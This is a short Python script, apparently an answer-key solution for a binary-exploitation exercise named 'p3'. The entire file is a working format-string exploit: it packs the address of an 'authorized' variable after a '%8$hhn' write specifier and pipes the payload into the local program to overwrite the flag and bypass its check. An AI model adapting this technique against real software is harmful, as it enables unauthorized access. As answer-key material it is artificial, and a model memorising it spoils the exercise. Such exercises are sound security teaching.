#!/usr/bin/env python3
"""Run this from the p3/ folder: python3 ../answers/p3/solve.py"""
import struct
import subprocess

ADDR = 0x4040A0  # &authorized, from: nm ./p3 | grep authorized
payload = b"%7$c%8$hhn".ljust(16, b".") + struct.pack("<Q", ADDR) + b"\n"
print(subprocess.run(["./p3"], input=payload, capture_output=True).stdout.decode("latin-1"))
